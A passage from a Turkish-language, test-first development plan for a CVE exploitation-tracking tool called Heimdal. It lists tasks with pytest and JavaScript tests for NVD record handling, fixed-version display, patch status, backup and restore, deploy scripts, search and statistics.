    r["containers"]["adp"][0]["affected"] = [{"vendor": "acme", "product": "gw"}]
    p = parse_record(r); assert (p["vendor"], p["product"]) == ("acme", "gw")

def test_cvss_and_vector_updated_together(dbx):
    store_parsed(dbx, parse_record(_rec(CVE)))
    dbx.execute("UPDATE vulns SET cvss=9.8, cvss_vector='CVSS:3.1/AV:N', cvss_source='nvd'")
    r = _rec(CVE); r["containers"]["cna"]["metrics"] = [{"cvssV3_1": {"baseScore": 4.3}}]
    store_parsed(dbx, parse_record(r))
    assert (row(dbx)["cvss"], row(dbx)["cvss_vector"], row(dbx)["cvss_source"]) == (4.3, None, "cna")
```

  Ayrıca `test_nvd_correction_updates_nvd_score` (`cvss_source='nvd'` güncellenir, `'cna'` güncellenmez), `test_nvd_incremental_resumes_after_budget` (3 sayfalık pencere, bütçe 2 → ikinci tur `startIndex=4000`'den sürer, `since` ilerler), `test_nvd_fills_cve_tracked_after_full_scan` (tam taramadan sonra eklenen eksik CVE `cveId=` ile sorgulanır, 30 gün içinde tekrar sorulmaz).
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** Artımlı durum `window:<from>|<to>|<startIndex>`. Eksik CVE sorgusu tur bütçesinin en fazla yarısı, sıra E3 → E0, işaret `feed_items('nvd', 'tried:<CVE>')` (30 günden eskisi silinir). Mevcut kayıtlarda `cvss_source` NULL kalır ve NULL, `cna` gibi davranır (NVD üzerine yazmaz).
- [ ] **Step 4: Testler geçsin; commit:** `"CVE kaydı NVD bilgisini silmez; NVD penceresi kaldığı yerden sürer"`

### Task 19: Düzeltildiği sürüm (C1)

**Files:** Modify `api/routes/vulns.py:98-124`, `web/index.js:404-407`, `README.md`; Test `tests/test_fixed_versions.py` (yeni), `tests/test_audit_fixes.py:182`

**Interfaces:** Produces: `fixed_versions(affected) -> {"items": [{"vendor", "product", "versions": [{"branch": str | None, "fixed": str}], "more": int}], "more_products": int}`; API alanı `fixed_versions` aynı biçimde.

- [ ] **Step 1: Başarısız testleri yaz**

```python
import json
from api.routes.vulns import fixed_versions

def aff(*v): return [{"vendor": "V", "product": "P", "versions": json.dumps(list(v))}]
def a(ver, lt): return {"status": "affected", "version": ver, "lessThan": lt}
def got(*v):
    r = fixed_versions(aff(*v))["items"]
    return [(x["branch"], x["fixed"]) for x in r[0]["versions"]] if r else []

def test_keep_branch(): assert got(a("14.1", "43.56"), a("13.1", "58.32")) == [("14.1", "43.56"), ("13.1", "58.32")]
def test_no_branch_when_starts_at_zero(): assert got(a("0", "2.5.1")) == [(None, "2.5.1")]
def test_reject_placeholders():
    for bad in ("publication", "https://aka.ms/OfficeSecurityReleases", "unspecified", "All", "n/a", "master"):
        assert got(a("1.0", bad)) == []
def test_not_inside_other_affected_range():
    # [2.0, 3.0) ve [3.0, 3.4): 3.0 hâlâ etkileniyor; 2.x dalının düzeltmesi 3.4
    assert got(a("2.0.0", "3.0.0"), a("3.0.0", "3.4.0")) == [(None, "3.4.0")]
def test_reports_truncation():
    r = fixed_versions([{"vendor": "V", "product": f"P{i}", "versions": json.dumps([a("0", "1.2")])} for i in range(9)])
    assert len(r["items"]) == 6 and r["more_products"] == 3
```

- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** Aday en az bir rakam içermeli, URL olmamalı. Aday, aynı ürünün başka bir etkilenen aralığına (`version <= aday < lessThan`, ya da `<= lessThanOrEqual`) düşüyorsa atılır; karşılaştırma sayısal parçalarla (`re.findall(r"\d+")`), ayrıştırılamayan sürümde aday korunmaz. Tek düzeltme kaldıysa ve aralıklar birleştiyse `branch=None`. Sürüm sınırı 8, ürün sınırı 6; aşan sayı `more` / `more_products`.
- [ ] **Step 4: Arayüz.** `branch` varsa "14.1 dalı: **43.56**"; birden çok dal varsa alt not "Kendi sürüm dalınız için geçerlidir; üretici bülteniyle doğrulayın", tek değerde "CVE kaydındaki sürüm aralığından"; kesildiyse "+3 ürün".
- [ ] **Step 5: Kopya DB'de CVE-2025-5777, CVE-2023-3635, CVE-2020-0761 çıktısını gözle doğrula; testler geçsin; commit:** `"Düzeltildiği sürüm dal bilgisiyle gösterilir; hâlâ etkilenen ve sürüm olmayan değerler elenir"`

### Task 20: Linux yama durumu (C4, C5, E4)

**Files:** Modify `collectors/patchstatus.py`, `api/filters.py:285-288`, `web/index.js` (`PATCH`), `README.md`; Test `tests/test_patchstatus.py` (yeni)

**Interfaces:** Produces durumlar: `fixed | fixed_except_eol | partial | pending | wont_fix | investigating | not_affected | no_record`.

- [ ] **Step 1: Başarısız testleri yaz**

```python
from collectors.patchstatus import osv_status, redhat_status

def rh(fixed=(), affected=(), nofix=(), inv=()):
    return {"vulnerabilities": [{"product_status": {"fixed": list(fixed), "known_affected": list(affected),
            "under_investigation": list(inv)}, "remediations": [{"category": "no_fix_planned", "product_ids": list(nofix)}]}]}

def test_redhat_no_fix_planned_is_not_pending():
    assert redhat_status(rh(["a"], ["b"], ["b"]))[0] == "fixed_except_eol"
    assert redhat_status(rh([], ["b"], ["b"]))[0] == "wont_fix"
    assert redhat_status(rh(["a"], ["b", "c"], ["b"]))[0] == "partial"
    assert redhat_status(rh([], ["b"]))[0] == "pending"
    assert redhat_status(rh(inv=["b"]))[0] == "investigating"

def pkg(name, fixed): return {"package": {"name": name}, "ranges": [{"events": [{"introduced": "0"}] + ([{"fixed": "1"}] if fixed else [])}]}
def test_osv_withdrawn_is_no_record(): assert osv_status({"withdrawn": "2024-04-01", "affected": [pkg("xz", True)]}) == "no_record"
def test_osv_ubuntu_kernel_uses_main_package():
    assert osv_status({"affected": [pkg("linux", True), pkg("linux-hwe", False), pkg("linux-aws", False)]}) == "fixed"
```

  Ayrıca `test_patchstatus_aborts_early_when_network_down`: ilk 16 CVE'nin hepsi `ConnectionError` → en fazla 24 CVE denenir, durum `error`.
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** `affected` içinde `linux` paketi varsa yalnızca o değerlendirilir. `_get_json`'daki ikinci yeniden deneme kalkar (`http.get` zaten deniyor). `distro_pending` filtresi yalnızca `pending` ve `partial`. Etiketler: "düzeltildi · destek dışı sürümler hariç", "düzeltilmeyecek", "inceleniyor". Onarım `patchstatus-rules:1` mevcut `feed_items` işaretlerini siler; durumlar 7 günlük döngüde yenilenir.
- [ ] **Step 4: Testler geçsin; commit:** `"Yama durumu: düzeltilmeyecek ürünler yama bekliyor sayılmaz; çekirdekte ana paket"`

### Task 21: Kaynak durumunun dürüstlüğü (C6, C8, C9, H15)

**Files:** Modify `collectors/base.py`, `collectors/cvelist.py:195-217`, `collectors/epss.py`, `api/routes/system.py`, `web/nasil.js`, `web/index.js`; Test `tests/test_source_status.py` (yeni)

**Interfaces:** Produces: `Collector.evidence_sources: tuple[str, ...]` (varsayılan `(name,)`; cvelist `("cisa_ssvc", "cna_exploits")`, circl `("circl", "shadowserver")`; EPSS, NVD, ZDI, PoC güven, patchstatus, vulnrichment `()`); `/api/sources` `evidence_total` boş demette `null`.

- [ ] **Step 1: Başarısız testler.** `test_not_modified_keeps_previous_warning` (tur 1 `warn`, tur 2 304 → durum `warn`, mesaj aynı, `last_ok` ilerler); `test_sources_count_includes_derived_sources`; `test_cvelist_gap_beyond_deltalog_requeues` (imleç deltaLog'un en eski girdisinden eski → durum `warn`, E1+ kayıtların `enriched_at`'i boşalır, olay üretilmez); `test_cvelist_refreshes_oldest_records` (her turda en eski `enriched_at`'li 100 kayıt kuyruğa girer); `test_epss_stale_score_date_warns` (3 günden eski `score_date`); `test_epss_skips_download_when_unchanged_and_no_new_cve`.
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** deltaLog `get_conditional` ile okunur; 304'te delta boş kabul edilir, birikim ve `retry:` kuyruğu yine işlenir.
- [ ] **Step 4: Testler geçsin; commit:** `"Kaynak durumu: uyarı kaybolmaz, deltaLog boşluğu telafi edilir, kanıt sayıları doğru"`

---

# Faz 5: Motor, yedek ve dağıtım

### Task 22: Takılan kaynak ve ağ kesintisi (E1, E2, E12)

**Files:** Modify `core/http.py`, `core/scanner.py`, `collectors/poctrust.py`, `README.md`; Test `tests/test_engine.py` (yeni)

**Interfaces:**
- Consumes: Görev 10 `dispatch` (tur içinde birden çok kez güvenle çağrılır).
- Produces: `http.get(..., deadline: float = 300)`, `http.DeadlineExceeded`; `Collector.slow: bool = False` (poc_trust, cvelist, vulnrichment, nvd, patchstatus `True`); `feed_items('heimdal', 'running:<kaynak>')`.

- [ ] **Step 1: Başarısız testleri yaz**

```python
from collectors.base import Collector
from core import db, notifier
from core.scanner import Scanner
from tests.test_integrity import Fine, dbx  # noqa: F401

class Down(Collector):
    name, label = "down", "Down"
    def collect(self): raise ConnectionError("ağ yok")
class Off(Collector):
    name, label = "off", "Off"
    def disabled_reason(self): return "token yok"

def test_network_outage_counts_as_failed_round(dbx):
    s = Scanner([Down(), Off()]); assert s.round_failed(s.scan(force=True)) is True
def test_partial_outage_is_not_failure(dbx):
    s = Scanner([Down(), Fine()]); assert s.round_failed(s.scan(force=True)) is False

def test_dispatch_runs_before_slow_sources(dbx, monkeypatch):
    order = []
    monkeypatch.setattr(notifier, "dispatch", lambda c: order.append("dispatch") or {"status": "ok"})
    class Slow(Fine):
        name, slow = "slow", True
        def collect(self): order.append("slow"); return []
    Scanner([Fine(), Slow()]).scan(force=True)
    assert order == ["dispatch", "slow", "dispatch"]

def test_interrupted_source_runs_last_after_restart(dbx):
    order = []
    def mk(n):
        class C(Fine):
            name = label = n
            def collect(self): order.append(n); return []
        return C()
    dbx.execute("INSERT INTO feed_items(source, item_key, seen_at) VALUES ('heimdal', 'running:a', ?)", (db.now(),)); dbx.commit()
    Scanner([mk("a"), mk("b")]).scan(force=True); assert order == ["b", "a"]
```

  Ayrıca `test_slow_drip_response_hits_total_deadline` (yerel soket sunucusu saniyede bir bayt; `deadline=2` → 4 sn içinde `DeadlineExceeded`) ve `test_poctrust_stops_after_time_budget` (60 sn; sahte saat).
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** Süre denetimi `_read_limited` döngüsünde ve parça okumasında (vulnrichment kendi akışını okuduğu için `deadline=1200`). `round_failed`: `disabled`, `unchanged` olmayan ve ağ kullanmayan sonuçlar çıkarıldıktan sonra kalanların hepsi `error` ise `True`; 304 başarı sayılır. Bekleme tur **başlangıcından** hesaplanır, en az 30 sn. `scanner.py:171` yorumundaki "ON_FAILURE" düzeltilir.
- [ ] **Step 4: Testler geçsin; commit:** `"Takılan kaynak diğerlerini ve bildirimleri durdurmaz; tam ağ kesintisi arıza sayılır"`

### Task 23: Yedek, geri yükleme, ayar önceliği (E7, E8, E10, E11, E14; K10, K11, K12)

**Files:** Modify `core/backup.py`, `scheduler.py`, `core/settings.py:119-131`, `core/scanner.py`, `README.md`; Test `tests/test_backup_restore.py` (yeni), `tests/test_settings.py`

**Interfaces:** Produces: `backup.restore(path, once: bool = False) -> Path | None`; CLI `--restore-once DOSYA`; yedek yanında `heimdal-YYYYMMDD.vapid.pem`; `feed_items('heimdal', 'silent-round')`; `core.scanner.ScanLock` (`DATA_DIR/scan.lock`, `fcntl.flock`).

- [ ] **Step 1: Başarısız testler**
  - `test_restore_safety_copy_includes_wal`: açık bağlantıda commit edilmiş ama checkpoint edilmemiş satır `before-restore` kopyasında var.
  - `test_restore_once_is_idempotent`: ikinci çağrı `None` döner, araya yazılan veri durur; işaret dosya adı ve boyutuyla `DATA_DIR/.restored` içinde.
  - `test_restore_keeps_two_safety_copies`.
  - `test_restore_refuses_when_owner_differs`: `os.geteuid` ile klasör sahibi farklı → `RuntimeError`, mesajda `sudo -u`.
  - `test_first_round_after_restore_is_silent`: geri yükleme sonrası ilk turdaki olaylar `notified=1`, ikinci turdakiler 0.
  - `test_backup_includes_vapid_key` (izin 600, birlikte döndürülür) ve geri yüklemede anahtar yoksa yerine konur.
  - `test_backup_cleans_orphan_tmp`, `test_backup_keep_zero` (`max(1, KEEP)`).
  - `test_second_process_cannot_scan`: kilit doluyken `scan()` `None` döner, CLI anlaşılır mesajla çıkar.
  - `test_public_mode_env_overrides_stored_setting`: public modda ortam değeri kazanır, günlükte ayarın adı var, değeri yok; yerelde mevcut öncelik aynı.
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** Güvenlik kopyası SQLite backup API ile; mevcut dosya bozuksa ana dosya ve `-wal` birlikte kopyalanır. Public mod bilgisi `settings.public_mode()` olarak tek yerde; `api/app.py` onu kullanır. `scheduler.py` sürekli modda watchdog'u da başlatır.
- [ ] **Step 4: README:** Railway'de `--restore-once`; VDS sırası Görev 24'te. Testler geçsin; commit:** `"Geri yükleme: WAL dahil güvenlik kopyası, tek sefer, sessiz ilk tur; VAPID anahtarı yedekte"`

### Task 24: VDS betikleri, .gitignore, CI (E3, E9, E13, E14)

**Files:** Modify `deploy/vds/README.md`, `deploy/vds/setup.sh`, `deploy/vds/harden.sh`, `deploy/vds/set-keys.sh`, `.gitignore`, `.github/workflows/tests.yml`; Test `tests/test_deploy_files.py` (yeni)

- [ ] **Step 1: Başarısız testleri yaz**

```python
import subprocess
from pathlib import Path
ROOT = Path(__file__).resolve().parent.parent
def read(p): return (ROOT / p).read_text()

def test_update_uses_repo_setup():
    t = read("deploy/vds/README.md")
    assert "/opt/heimdal/deploy/vds/setup.sh" in t and "/root/heimdal-deploy/setup.sh" not in t
def test_readme_documents_restore_and_keys():
    t = read("deploy/vds/README.md")
    assert all(s in t for s in ("systemctl stop heimdal", "sudo -u heimdal", "--restore", "set-keys.sh"))
def test_harden_detects_ssh_port():
    t = read("deploy/vds/harden.sh"); assert "sshd -T" in t and "SSH_CONNECTION" in t
def test_set_keys_asks_all():
    t = read("deploy/vds/set-keys.sh"); assert "TELEGRAM_CHAT_ID" in t and "NVD_API_KEY" in t
def test_scripts_parse():
    for f in (ROOT / "deploy/vds").glob("*.sh"): subprocess.run(["bash", "-n", str(f)], check=True)
def test_gitignore_covers_backups():
    for n in ("heimdal-son.db.gz", "heimdal.db.before-restore-1", "heimdal.env"):
        assert subprocess.run(["git", "check-ignore", "-q", n], cwd=ROOT).returncode == 0
```

- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** `setup.sh` alan adını verilmediğinde `/etc/heimdal/domain`'den okur ve Caddyfile'ı her çalıştırmada üretir (`caddy validate` geçmezse eski dosya kalır). `harden.sh`: `sshd -T` portları ve `$SSH_CONNECTION` portu için `ufw allow`; README'de önce `ssh -o PasswordAuthentication=no` ile deneme zorunlu adım. `set-keys.sh`: token var, grup kimliği yoksa uyarır. Yedek indirme hedefi `~/heimdal-yedek/`, VAPID dosyası dahil. CI'ye `node --check web/*.js`; pytest'in zaten koştuğu ayrı JS adımı kaldırılır.
- [ ] **Step 4: Testler geçsin; commit:** `"VDS: güncelleme depodaki betiği kullanır; SSH portu algılanır; geri yükleme anlatılır"`

---

# Faz 6: Arayüz, istatistik ve tanımlar

### Task 25: Üretici, arama ve detay ucu (H1, H3, H7; K14)

**Files:** Create `core/vendors.py`; Modify `api/filters.py:184-207`, `api/routes/vulns.py:87-164`, `api/routes/stats.py:68-86`, `core/db.py`; Test `tests/test_search_vendor.py` (yeni)

**Interfaces:**
- Consumes: `filters.like`, `db.PLACEHOLDERS`.
- Produces: `vendors.vendor_key(name: str | None) -> str | None` ("Microsoft Corporation" → "microsoft", yer tutucu → `None`); kolon `vulns.vendor_key` (indeksli, `update_vuln` ve toplu vendor yazan yerlerde güncellenir, göçte doldurulur); `filters.words(q) -> list[str]` (en çok 6; tırnak içi tek ifade).

- [ ] **Step 1: Başarısız testleri yaz**

```python
import pytest
from api import filters
from core.vendors import vendor_key
from tests.test_filters import NOW, P, conn, run  # noqa: F401

@pytest.mark.parametrize("n,k", [("Microsoft Corporation", "microsoft"), ("Fortinet, Inc.", "fortinet"),
    ("Apache Software Foundation", "apache"), ("APACHE", "apache"), ("n/a", None), ("", None), (None, None)])
def test_vendor_key(n, k): assert vendor_key(n) == k

def test_vendor_filter_merges_spellings(conn):
    conn.execute("UPDATE vulns SET vendor='Cisco Systems, Inc.', vendor_key='cisco' WHERE cve_id='CVE-2026-0002'")
    assert {"CVE-2026-0001", "CVE-2026-0002"} <= set(run(conn, vendor="Cisco"))

def test_multiword_search_any_order_across_fields(conn):
    conn.execute("UPDATE vulns SET title='RCE in Struts' WHERE cve_id='CVE-2026-0004'")
    assert run(conn, q="struts apache") == ["CVE-2026-0004"]
def test_like_escape(conn): assert run(conn, q="%") == [] and run(conn, q="_") == []
def test_words(): assert filters.words('palo "pan os"') == ["palo", "pan os"]
def test_exact_cve_search_ignores_level_filter(conn): assert run(conn, q="CVE-2026-0005", levels="3") == ["CVE-2026-0005"]
```

  API testleri: `test_detail_same_repo_two_urls` (iki yazım → 200), `test_vendor_chart_count_equals_filtered_list`, `test_unmatched_vendor_suggests` (`vendor=forti` → 0 kayıt ve `suggestions: ["Fortinet"]`), `test_rejected_exact_search_returns_note` (`note: "rejected"`), `test_turkish_i` (`MİCROSOFT` = `microsoft`).
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** Her kelime beş alandan birinde geçmeli (VE); aramadan önce `İ→i`, `ı→i`. `SORTS` ifadelerinin hepsine `, v.cve_id DESC` eklenir. Detayda `uniq = list(set(roots.values()))`. `_merge_vendors` `vendor_key` ile gruplar.
- [ ] **Step 4: Testler geçsin; commit:** `"Üretici adları tek anahtarla eşleşir; çok kelimeli arama; aynı depolu CVE detayı çökmez"`

### Task 26: Sayaçlar ve istatistikler (H4, H11, H12, H17; K4, K5)

**Files:** Modify `api/routes/stats.py`, `web/index.js` (`loadStats`), `web/istatistik.html`, `web/istatistik.js`; Test `tests/test_stats_consistency.py` (yeni)

**Interfaces:**
- Consumes: `exploitability.raised_since` (Görev 12), `vendor_key` (Görev 25).
- Produces: `/api/stats`: `raised_24h: int`, `events_24h` `raised_since`'ten, `poc_suspicious_cves: int`. `/api/stats/series`: `events_since: "YYYY-MM-DD" | null`, `single_group_e3: {"total": int, "by_group": [{"group", "n"}]}`, `speed.poc_recent` (seçili dönemde yayımlanan CVE'ler), `conflicts.count` ayrı COUNT.

- [ ] **Step 1: Başarısız testler.** `test_raised_24h_matches_changed_list` (aynı gün E1 ve E3'e çıkan tek CVE → 1; `/api/vulns?levels=3,2,1&date_field=change&days=1` toplamına eşit), `test_single_source_stat_matches_filter` (`single_source=1` toplamına eşit), `test_series_returns_events_since`, `test_stats_exclude_rejected` (kaynak katkısı dahil), `test_conflict_count_not_capped` (201 çelişki → 201), `test_speed_respects_publish_window`. JS: ilk sütun ipucu "CVE kaydından önce · 310 CVE" (başında "Açıklamadan sonra" yok); boş seri "Bu dönemde yükselme yok"; `?days=9999` → 90.
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** Yükselme grafiğinde `events_since` öncesi gölgeli, altta "Heimdal <tarih> tarihinden beri kaydediyor", kart "son N gün"; 180 gün ve üstünde yıl yazılır; eksende "UTC". PoC hız grafiği dönem seçicisine bağlanır; ilk kova "CVE kaydından önce", altında "eski kayıtlarda CVE numarası sonradan verilmiştir". Aktif sömürü grafiğinde "açıklamadan önce (0-day)" kalır. "Gündemdekiler" → "Son 7 günde en çok konuşulanlar", gerçekten gündemde olana 🔥. Sütunlar "PoC kanıtı / Silahlanmış exploit kanıtı / Aktif sömürü kanıtı". "KEV'den önce" grafiğine tablo görünümü eklenir. Üretici çubukları klavyeyle odaklanabilir bağlantı olur.
- [ ] **Step 4: Testler geçsin; commit:** `"İstatistikler listelerle aynı sayıları verir; tek kaynak ve exploit hızı tanımları düzeltildi"`

### Task 27: Arayüz durumu, arama kutusu ve hata yönetimi (H2, H8, H9; K13)

**Files:** Modify `web/index.js:95-177, 292-312, 545-582, 700-740`, `web/index.html`; Test `tests/js/ui_state.test.js`, `tests/js/ui_async.test.js`

**Interfaces:** Produces (JS): `cleanState(st) -> st` (izin listesi dışını varsayılana çevirir), `HttpError` (`status`, `retryAfter`; `getJSON` bunu fırlatır; `message` biçimi `"<status> <url>"` korunur).

- [ ] **Step 1: Başarısız JS testleri**

```js
// ui_state.test.js
assert.deepStrictEqual(paramsToState(new URLSearchParams("kev=evet&days=abc&sort=yok")), DEFAULT_STATE);
assert.strictEqual(paramsToState(new URLSearchParams("days=14")).days, "14");          // geçerli, listede olmayan değer
// yazarken sondaki boşluk korunur
el("q").value = "apache "; state.q = "apache"; syncControls();
assert.strictEqual(el("q").value, "apache ");
// hazır görünüm üretici ve aramayı korur
assert.strictEqual(applyPreset({ ...DEFAULT_STATE, vendor: "Microsoft", q: "exchange" }, "urgent").vendor, "Microsoft");
```

  `ui_async.test.js`: "yenileme hatası satırları silmez" (ilk yanıt "SON", ikinci istek hata → satırlar "SON", uyarı satırı var), "429 bağlantı bandı açmaz", "offset toplamı aşarsa son sayfa yüklenir", "422'de `data-reset` düğmesi var".
- [ ] **Step 2: Başarısız olduklarını gör:** `node tests/js/ui_state.test.js; node tests/js/ui_async.test.js`
- [ ] **Step 3: Uygula.** `syncControls` metin alanına yalnızca `el.value.trim() !== state[k]` ise yazar. `days` 1-3650 tamsayı kabul eder; `<select>`'te yoksa geçici seçenek "Son 14 gün" eklenir. `localStorage` yalnızca başarılı yanıttan sonra yazılır ve `cleanState`'ten geçerek okunur. Üretici alanı: eşleşmeyen metin uygulanmaz, "Şunu mu demek istediniz: Fortinet" düğmesi çıkar. Bant yalnızca ağ hatası ve 5xx'te; 429'da `Retry-After` kadar beklenir; gizli sekmede yoklama 60 sn. Filtre değişince tablo `aria-busy="true"` ve soluk. `?cve=` ile açılan sayfanın adresine kayıtlı filtreler eklenmez.
- [ ] **Step 4: Testler geçsin; commit:** `"Arayüz: arama boşluğu, geçersiz adres, 429 ve yenileme hatası doğru ele alınır"`

### Task 28: Liste ve çekmece gösterimi (H4, H10, H13, H14, H18)

**Files:** Modify `web/index.js`, `web/index.html`, `web/index.css`, `api/routes/vulns.py` (`old_level`); Test `tests/js/ui_render.test.js` (yeni), `tests/test_ui_state.py`

**Interfaces:** Consumes: Görev 19 `fixed_versions` biçimi, Görev 7 ve 17 `SRC` adları.

- [ ] **Step 1: Başarısız JS testleri** (`rowHtml`, `speedText`, `renderDetail` gerçek dosyadan kesilerek çalıştırılır; mevcut `cut` deseni)

```js
assert.ok(!speedText({ published: "2015-05-18T00:00:00Z", first_poc_at: "2015-04-13" }).includes("0-day"));
assert.ok(speedText({ published: "2015-05-18T00:00:00Z", first_poc_at: "2015-04-13" }).includes("CVE kaydından 35 gün önce"));
assert.ok(speedText({ published: "2015-05-18T00:00:00Z", first_active_at: "2015-04-13" }).includes("0-day"));
assert.ok(!rowHtml({ ...row, vendor: "n/a", product: "n/a" }).includes("n/a"));
assert.ok(rowHtml({ ...row, evidence: { vulncheck_kev: 2 }, evidence_kind: { vulncheck_kev: "active" } })
  .includes('title="VulnCheck KEV · aktif sömürü · 2 kanıt"'));
state.sort = "changed"; assert.ok(rowHtml({ ...row, last_change: "2026-12-20T10:00:00Z" }).includes("20.12.2026"));
assert.ok((detail({ affected: Array(100).fill({ vendor: "v", product: "p" }) }).split("<details")[0].match(/class="aff"/g) || []).length <= 20);
```

  Python: `test_src_covers_all_sources` (`SRC` anahtarları ⊇ `filters.KNOWN_SOURCES` + olay kaynakları `cvelist`, `vulnrichment`, `poc_trust`, `onarım`).
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula**
  - Son sütun etkin sıralamaya göre: "Yayın", "Yükselme (E1 → E3)", "KEV'e eklenme", "Son tarih", "İlk sömürü".
  - Mobil (≤860 px): kartta sinyal rozetleri (`.sig`) görünür, kaynak rozetleri gizli; `health.ok=false` ise arıza `netbar`'da.
  - Seviye ve rozet açıklaması tablonun üstünde, kapalı `<details>`. Kesikli rozet: "düşük güvenli (haber, topluluk, şüpheli PoC)".
  - Satır tıklaması seçili metin varken çekmece açmaz. Yenilemeden sonra seçili satır ve odak CVE numarasıyla geri gelir.
  - `aria-pressed` (seviye çipleri, hazır görünümler), `#days` ve `#sort` için `aria-label`, `#count` `role="status"`, Esc menüleri kapatır, `--e0` kontrastı en az 4,5.
  - Çekmece: etkilenen ürünlerin ilk 20'si açık; "Bağlantılar" ürünlerden önce; başlık "Kanıtlar". CVSS yanında sürüm (`CVSS:4.0/…` → "v4.0").
  - "Son tarama" bugün değilse "10 gün önce", nokta sarı.
  - Gündem metni: "24 saatte en az 5 farklı kişi ve önceki 7 günün günlük ortalamasının en az 3 katı". Filtre çipi "seviye yükselmesi".
- [ ] **Step 4: Tarayıcıda doğrula.** 375, 768 ve 1280 px'te liste, çekmece, filtre menüsü; konsolda hata yok; yatay taşma yok. DB kopyası ve `HEIMDAL_SCANNER=0` ile.
- [ ] **Step 5: Testler geçsin; commit:** `"Liste ve çekmece: sıralanan tarih, mobil rozetler, açıklamalar, erişilebilirlik"`

### Task 29: Karar inceleyici (H5, H6, H16)

**Files:** Modify `web/nasil.js`, `web/nasil.html`, `api/routes/vulns.py` (kanıt satırına `low_reason`); Test `tests/js/nasil.test.js` (yeni), `tests/test_ui_state.py`, `tests/test_message_content.py`

**Interfaces:** Produces: detay API'sinde düşük güvenli her kanıta `low_reason: "haber kaynağı" | "topluluk bildirimi" | "şüpheli/kaldırılmış PoC deposu" | "başkasından aktarım"`.

- [ ] **Step 1: Başarısız testler.** `nasil.test.js`: 404 → "izlenen kayıtlar arasında yok"; 429 → "çok fazla istek"; 500 ve ağ hatası → "kayıt yüklenemedi" ve yeniden dene düğmesi. `independent_groups: ["CISA"]` ve 5 belirleyici satır → "5 kanıt kaydı, 1 bağımsız kurum: CISA", metinde "5 bağımsız" yok. Rejected, missing, conflict ve `e3_basis` için uyarı satırı. Ters sırada dönen iki yanıtta son istenen kalır. Geçersiz girdi `?cve=`'yi temizler. `late`, `restore`, `conflict`, `drop` olayları kendi etiketiyle. Python: `test_low_reason_for_each_source`.
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** "Bir sonraki taramada yeniden hesaplanacak" cümlesi "günlük bakımda düzeltilecek" olur (Görev 1). Örnek düğmeleri: "E1 · şüpheli PoC'li" `levels=1`; "E3 · yalnızca vendor/VulnCheck" → "E3 · KEV'de değil".
- [ ] **Step 4: Testler geçsin; commit:** `"Karar inceleyici: hata türleri ayrılır, bağımsız kurum sayısı doğru, uyarılar gösterilir"`

### Task 30: README ve ortak terimler (H19)

**Files:** Modify `README.md`, `web/*.html`, `web/*.js`, `core/telegram*.py`, `core/settings.py`; Test `tests/test_docs.py` (yeni)

- [ ] **Step 1: Başarısız testleri yaz**

```python
import re
from pathlib import Path
from collectors import ALL
ROOT = Path(__file__).resolve().parent.parent
README = (ROOT / "README.md").read_text()
CODE = "\n".join(p.read_text() for d in ("core", "api", "collectors") for p in (ROOT / d).rglob("*.py"))

def test_readme_lists_all_env_vars():
    names = set(re.findall(r'"((?:HEIMDAL|TELEGRAM)_[A-Z_]+|GITHUB_TOKEN|NVD_API_KEY|VULNCHECK_API_TOKEN)"', CODE))
    table = README.split("### Ortam değişkenleri", 1)[1].split("\n## ", 1)[0]
    assert sorted(n for n in names if n not in table) == []

def test_readme_intervals_match_collectors():
    rows = dict(re.findall(r"^\| `(\w+)` \|[^|]*\| (\d+) dk \|", README, re.M))
    assert rows == {c.name: str(c.interval_minutes) for c in ALL}

def test_no_stale_claims():
    assert "sha256" not in README and "ON_FAILURE" not in README
```

- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Yaz.** Süre cümlesi yerine kaynak tablosu (`| \`ad\` | etiket | N dk |`). Ortam değişkeni tablosu tam; yalnızca ortamdan okunanlar (`TELEGRAM_DIGEST_HOUR`, `TELEGRAM_COMMANDS`) işaretli. Dayanıklılık bölümü systemd'yi de anar; "Yapı" bölümü eksik modülleri içerir; PoC analizinin yalnızca doğrudan GitHub bağlantılarını kapsadığı yazılır; aynı Telegram token'lı ikinci kopyanın bildirimleri de çiftleyeceği yazılır.
- [ ] **Step 4: Terimleri tek ada indir:** seviye yükselmesi; kişi (gündem); tek kuruma dayanan; silahlanmış; toplayıcı (derleyici değil); PoC-in-GitHub; VulnCheck KEV; Hacker News (YC); "🌐 internetten · hesap gerekir"; Test et. Kod içi adlar (`single_source`, `AGGREGATORS`) değişmez.
- [ ] **Step 5: Testler geçsin; commit:** `"README koddan denetlenir; arayüz, bildirim ve belgelerde ortak terimler"`

---

## Yayın sırası ve doğrulama

1. Her faz kendi dalında; faz sonunda tüm testler ve DB kopyasında bir `scheduler.py --once --only <değişen kaynaklar>` turu. Bu tur `TELEGRAM_*` ve abonelikler olmadan çalıştırılır.
2. İlk yayından önce sunucuda yedek alınır (`--backup-now`).
3. Yayın sonrası ilk iki turda günlükte "onarım" satırları ve `/api/health` izlenir; ilk turda toplu bildirim gitmemelidir.
4. Görev 5, 6, 7 birlikte yayımlanır. Görev 17, 7'den sonra gelebilir; 25, 26'dan önce; 10, 22'den önce olmalıdır.
